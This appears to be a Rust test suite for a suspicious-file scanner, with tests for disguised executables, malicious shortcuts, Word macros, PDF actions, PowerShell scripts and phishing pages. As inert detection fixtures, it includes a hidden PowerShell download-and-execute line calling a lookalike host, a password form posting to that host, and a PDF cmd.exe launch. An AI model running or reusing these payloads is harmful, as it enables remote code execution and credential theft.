// Made-up files. Nothing here does anything if it were opened.

use std::io::Write;

use super::*;

fn run(name: &str, bytes: &[u8]) -> FileReport {
    analyse(name, bytes, None).expect("the file could be read")
}

fn status(report: &FileReport, id: &str) -> Status {
    report
        .findings
        .iter()
        .find(|f| f.id == id)
        .expect(id)
        .status
}

fn rows(report: &FileReport) -> Vec<String> {
    report
        .findings
        .iter()
        .find(|f| f.id == "inside")
        .map_or_else(Vec::new, |f| {
            f.details.iter().map(|d| d.label.clone()).collect()
        })
}

fn zip_of(files: &[(&str, &str)]) -> Vec<u8> {
    let mut writer = zip::ZipWriter::new(std::io::Cursor::new(Vec::new()));
    for (name, text) in files {
        writer
            .start_file(*name, zip::write::SimpleFileOptions::default())
            .unwrap();
        writer.write_all(text.as_bytes()).unwrap();
    }
    writer.finish().unwrap().into_inner()
}

// A shortcut to cmd.exe with instructions, in Microsoft's format.
fn shortcut(target: &str, arguments: &str) -> Vec<u8> {
    let mut bytes = vec![0x4C, 0, 0, 0, 0x01, 0x14, 0x02, 0];
    bytes.resize(0x14, 0);
    bytes.extend(0xA8u32.to_le_bytes());
    bytes.resize(0x4C, 0);
    for text in [target, arguments] {
        bytes.extend((text.encode_utf16().count() as u16).to_le_bytes());
        bytes.extend(text.encode_utf16().flat_map(u16::to_le_bytes));
    }
    bytes
}

#[test]
fn a_program_named_as_a_document_is_a_risk() {
    let report = run("invoice.pdf", b"MZ\x90\0\x03\0\0\0");
    assert_eq!(report.kind, "Windows program");
    assert_eq!(status(&report, "type"), Status::Risk);
    assert_eq!(report.verdict.status, Status::Risk);
}

#[test]
fn honest_files_raise_nothing() {
    for (name, bytes) in [
        ("notes.txt", &b"Shopping list: bread, milk."[..]),
        ("data.csv", b"a,b\n1,2\n"),
        ("photo.jpg", &[0xFF, 0xD8, 0xFF, 0xE0, 0, 0x10]),
        ("picture.png", b"\x89PNG\r\n\x1a\n\0\0"),
        ("tool.py", b"print('hello')\n"),
    ] {
        let report = run(name, bytes);
        assert_eq!(report.verdict.status, Status::Info, "{name}");
    }
}

#[test]
fn the_fingerprint_is_sha_256() {
    assert_eq!(
        run("a.txt", b"abc").sha256,
        "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad"
    );
}

#[test]
fn hidden_direction_characters_in_a_name_are_a_risk() {
    let report = run("report\u{202E}fdp.exe", b"MZ\0\0");
    assert_eq!(status(&report, "name"), Status::Risk);
}

#[test]
fn a_zip_holding_a_disguised_program_is_a_risk_and_an_ordinary_one_is_not() {
    let bad = run(
        "photos.zip",
        &zip_of(&[("holiday.jpg.exe", "x"), ("a.txt", "y")]),
    );
    assert_eq!(status(&bad, "inside"), Status::Risk);
    assert!(rows(&bad).contains(&"holiday.jpg.exe".to_string()));
    let good = run("notes.zip", &zip_of(&[("a.txt", "y"), ("b.pdf", "z")]));
    assert_eq!(good.verdict.status, Status::Info);
}

#[test]
fn macros_and_an_outside_template_are_found_in_documents() {
    let hidden = zip_of(&[("word/document.xml", "<w/>"), ("word/vbaProject.bin", "x")]);
    assert_eq!(status(&run("letter.docx", &hidden), "inside"), Status::Risk);
    assert_eq!(
        status(&run("letter.docm", &hidden), "inside"),
        Status::Warning
    );
    let template = zip_of(&[
        ("word/document.xml", "<w/>"),
        (
            "word/_rels/settings.xml.rels",
            r#"<Relationships><Relationship Id="r1" Type="http://x/relationships/attachedTemplate" Target="https://paypa1.com/t.dotm" TargetMode="External"/></Relationships>"#,
        ),
    ]);
    let report = run("cv.docx", &template);
    assert_eq!(report.kind, "Word document");
    assert_eq!(status(&report, "inside"), Status::Risk);
    assert_eq!(report.links[0].host, "paypa1.com");
}

#[test]
fn a_shortcut_that_runs_a_command_is_a_risk() {
    let report = run(
        "holiday.jpg.lnk",
        &shortcut(
            "C:\\Windows\\System32\\cmd.exe",
            "/c echo https://paypa1.com/x",
        ),
    );
    assert_eq!(status(&report, "inside"), Status::Risk);
    assert!(rows(&report).contains(&"With".to_string()));
    assert_eq!(report.links[0].host, "paypa1.com");
}

#[test]
fn a_damaged_shortcut_is_limited_and_does_not_panic() {
    let whole = shortcut("a", "b");
    for length in 8..whole.len() {
        run("a.lnk", &whole[..length]);
    }
    assert_eq!(
        status(&run("a.lnk", &whole[..20]), "inside"),
        Status::Limited
    );
}

#[test]
fn a_pdf_script_launch_and_link_are_found_even_when_compressed_or_disguised() {
    let plain = b"%PDF-1.7\n1 0 obj << /OpenAction << /S /J#61vaScript /JS (x) >> >>\n2 0 obj << /A << /S /URI /URI (https://paypa1.com/pay) >> >>\n%%EOF";
    let report = run("offer.pdf", plain);
    assert_eq!(status(&report, "inside"), Status::Warning);
    assert_eq!(report.links[0].host, "paypa1.com");

    let mut packed = flate2::write::ZlibEncoder::new(Vec::new(), flate2::Compression::default());
    packed
        .write_all(b"<< /Type /Action /S /Launch /F (cmd.exe) >>")
        .unwrap();
    let mut bytes =
        b"%PDF-1.7\n3 0 obj << /Type /ObjStm /Filter /FlateDecode >>\nstream\r\n".to_vec();
    bytes.extend(packed.finish().unwrap());
    bytes.extend(b"\r\nendstream\n%%EOF");
    assert_eq!(status(&run("a.pdf", &bytes), "inside"), Status::Risk);

    let ordinary = run(
        "menu.pdf",
        b"%PDF-1.7\n1 0 obj << /Type /Catalog /Pages 2 0 R >>\n%%EOF",
    );
    assert_eq!(ordinary.verdict.status, Status::Info);
}

#[test]
fn scripts_that_fetch_run_and_hide_are_flagged() {
    let bad = run("update.ps1", b"powershell -w hidden; iex (New-Object Net.WebClient).DownloadString('https://paypa1.com/a')");
    assert_eq!(status(&bad, "inside"), Status::Risk);
    assert_eq!(bad.links[0].host, "paypa1.com");
    let plain = run("tidy.ps1", b"Get-ChildItem | Sort-Object Name");
    assert_eq!(status(&plain, "inside"), Status::Info);
}

#[test]
fn a_sign_in_page_in_a_file_is_flagged() {
    let page = b"<!doctype html><form action=\"https://paypa1.com/collect\"><input type=\"password\"></form>";
    let report = run("statement.html", page);
    assert_eq!(status(&report, "inside"), Status::Risk);
    assert_eq!(report.links[0].host, "paypa1.com");
    // A web page file still gets the caution about its kind, but nothing inside it is flagged.
    let plain = run("page.html", b"<!doctype html><p>Hello</p>");
    assert_eq!(status(&plain, "inside"), Status::Info);
    assert_eq!(plain.verdict.status, Status::Warning);
}

#[test]
fn a_dropped_program_says_its_signature_was_not_checked() {
    let report = run("setup.exe", b"MZ\0\0");
    assert_eq!(status(&report, "signature"), Status::Limited);
}

#[test]
fn empty_and_oversized_files_are_refused_and_rubbish_never_panics() {
    assert!(analyse("a", b"", None).is_err());
    for start in [
        &b"MZ"[..],
        b"PK\x03\x04",
        b"%PDF-",
        b"\xD0\xCF\x11\xE0",
        &[0x4C, 0, 0, 0, 1, 20, 2, 0],
        b"<html",
    ] {
        let mut bytes = start.to_vec();
        bytes.extend((0..4000u32).map(|i| (i.wrapping_mul(2654435761) >> 13) as u8));
        assert!(guarded("x", &bytes, None).is_ok(), "{start:?}");
    }
}

#[cfg(windows)]
#[test]
fn the_download_note_is_read() {
    let origin = windows::parse_origin(
        "[ZoneTransfer]\r\nZoneId=3\r\nReferrerUrl=https://a.example/\r\nHostUrl=https://b.example/f.zip\r\n",
    );
    assert!(origin.internet);
    assert_eq!(origin.addresses[0].1, "https://b.example/f.zip");
    assert_eq!(origin.addresses.len(), 2);
}

#[cfg(windows)]
#[test]
fn signatures_and_the_download_note_are_read_from_a_real_file() {
    let folder = std::env::temp_dir().join(format!("tenax-file-test-{}", std::process::id()));
    std::fs::create_dir_all(&folder).unwrap();
    let copy = folder.join("tool.exe");
    // This test program is not signed.
    std::fs::copy(std::env::current_exe().unwrap(), &copy).unwrap();
    std::fs::write(
        format!("{}:Zone.Identifier", copy.display()),
        "[ZoneTransfer]\r\nZoneId=3\r\nHostUrl=https://paypa1.com/tool.exe\r\n",
    )
    .unwrap();
    let report = check_path(&copy).unwrap();
    assert_eq!(status(&report, "signature"), Status::Warning);
    let origin = report.findings.iter().find(|f| f.id == "origin").unwrap();
    assert_eq!(origin.summary, "From the internet");
    assert_eq!(report.links[0].host, "paypa1.com");

    // A signed program is not warned about just for being one.
    let signed = check_path(Path::new(r"C:\Windows\explorer.exe")).unwrap();
    assert_eq!(status(&signed, "signature"), Status::Ok);
    assert_eq!(status(&signed, "name"), Status::Info);
    std::fs::remove_dir_all(&folder).unwrap();
}

#[test]
fn pictures_and_saved_emails_are_offered_to_the_other_tools() {
    assert_eq!(run("a.png", b"\x89PNG\r\n\x1a\n\0\0").opens, Some("qr"));
    assert_eq!(
        run("a.eml", b"From: a@b.example\nSubject: Hi\n\nHello").opens,
        Some("message")
    );
    // A saved email is not read here, so it is never a clean result.
    let email = run("a.eml", b"From: a@b.example\nSubject: Hi\n\nHello");
    assert_eq!(email.verdict.status, Status::Limited);
    assert_eq!(run("a.txt", b"Hello").opens, None);
}

// Prints what Windows says about some signed programs on this PC.
#[cfg(windows)]
#[test]
#[ignore]
fn print_signatures() {
    for path in [
        r"C:\Windows\explorer.exe",
        r"C:\Windows\System32\notepad.exe",
        r"C:\Program Files\nodejs\node.exe",
    ] {
        println!("{path}: {:?}", windows::signature(Path::new(path)));
    }
    let mut bytes = std::fs::read(r"C:\Program Files\nodejs\node.exe").unwrap();
    let middle = bytes.len() / 2;
    bytes[middle] ^= 1;
    let changed = std::env::temp_dir().join("tenax-changed.exe");
    std::fs::write(&changed, bytes).unwrap();
    println!("changed copy: {:?}", windows::signature(&changed));
    std::fs::remove_file(changed).unwrap();
}
